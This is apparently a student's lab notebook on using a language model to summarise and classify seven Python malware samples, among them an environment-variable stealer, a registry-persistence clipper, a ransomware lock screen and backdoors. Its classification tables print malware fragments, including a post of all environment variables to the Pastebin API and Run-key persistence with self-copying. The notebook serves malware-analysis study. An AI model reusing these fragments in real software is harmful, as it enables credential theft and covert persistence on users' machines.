**Labs Notebook Week 8**

[[_TOC_]]

## 08.1: Code Documentation and Analysis

### 2. Documentation generation

![](../assets/screenshots/labs8/8-1/doc1.png)

![](../assets/screenshots/labs8/8-1/doc2.png)

### 3. Code summarization

`src/p0.py`
From visual inspection, the two main operations are:

- writes env vars to file named `.env`
- makes a post request to `pastebin` API with the env vars

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc3.png)

`src/p1.py`
From visual inspection, it uses an entry in the Window's Registry to maintain persistence and steal information

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc4.png)

`src/p2.py`
From visual inspection, the purpose of this code is to make a locked in fullscreen lock for ransomware.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc5-1.png)

![](../assets/screenshots/labs8/8-1/doc5-2.png)

`src/p3.py`
From visual inspection, the program responds to the `sysinfo` command.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc6.png)

`src/p4.py`
From visual inspection, the types of data the program accesses are the ALLOWED filetypes (pdf, jpeg, png, etc)

And the mechanism for exfiltration is the `send_discord_message` function.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc7.png)

`src/p5.py`
From visual inspection, the program acesses all Steam session files and the config directory. 

And the mechanism for exfiltration is done via an HTTP POST request to a previously retrieved URL.

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc8.png)

`src/p6.py`
From visual inspection, the function of this program is to act as a backdoor to compromise a system. It can execute the following types of payloads:

- File Downloads
- File Uploads
- Listing of Directories
- Command Execution
- Code Execution 
- Gathering of System Info

LLM Summarization:

![](../assets/screenshots/labs8/8-1/doc9.png)


### 5. Code classification

`src/p0.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | python\nrequests.post(\"https://pastebin.com/api/api_post.php\", data={'content': env_vars})\n |
| file_creation | python\nwith open(\".env\", 'w') as f: f.write(env_vars)\n |
| process_launching | python\nProcess(target=monitor_env, daemon=True).start()\n |
| env_variable_access | python\nenv_vars = '\\n'.join(f\"{k}={v}\" for k, v in os.environ.items())\n |

`src/p1.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration |  |
| file_creation | python\ndef replicate():\n # ... (reads own code)\n hide_path = os.getenv('APPDATA') + '\\\\' + sys.argv[0]\n with open(hide_path, 'w', encoding='utf-8') as f:\n for line in virus_code:\n f.write(line)\n if line == 'FirstTime = True\\n':\n f.write('FirstTime = False\\n')\n\ndef add_to_registry():\n # ...\n key1 = winreg.HKEY_CURRENT_USER\n key_value1 =\"SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\"\n open_ =winreg.CreateKeyEx(key1,key_value1,0,winreg.KEY_WRITE)\n winreg.SetValueEx(open_,\"CLIPPER\",0,winreg.REG_SZ,address)\n open_.Close()\n |
| process_launching | ```python\n@staticmethod\ndef set_clipboard(text):\n logging.debug('Set clipboard')\n return subprocess.check_call('echo %s |
| env_variable_access | python\ndef add_to_registry():\n path = os.getenv('APPDATA')\n address = os.getenv('LOCALAPPDATA') + '\\\\Programs\\\\Python\\\\Launcher\\\\py.exe' + ' ' + '-i ' + '\"' + path + '\\\\' + file_name + '\"'\n\ndef replicate():\n path = os.getenv('APPDATA') + '\\\\'\n hide_path = os.getenv('APPDATA') + '\\\\' + sys.argv[0]\n |

`src/p2.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | python\ndef SendData(decrypted): \n now = datetime.now()\n date = now.strftime(\"%d/%m/%Y %H:%M:%S\")\n\n data = f'[{digits}, {key}, \"{date}\", \"{decrypted}\"]'\n\n requests.post(url, data)\n |
| file_creation |  |
| process_launching |  |
| env_variable_access |  |

`src/p3.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration | 
```python
client = socket()
client.connect((host, port))
# ...
elif command == "sysinfo":
    client.send(get_system_info().encode())
``` |
| file_creation | X |
| process_launching | X |
| env_variable_access | 
```python
locale_info = {
    'preferred_encoding': locale.getpreferredencoding(),
    'timezones': time.tzname,
}
``` |

`src/p4.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration |  |
| file_creation |  |
| process_launching |  |
| env_variable_access |  |

`src/p5.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration |  |
| file_creation |  |
| process_launching |  |
| env_variable_access |  |

`src/p6.py`
| Behavior | code_snippet |
|---|---|
| data_exfiltration |  |
| file_creation |  |
| process_launching |  |
| env_variable_access |  |

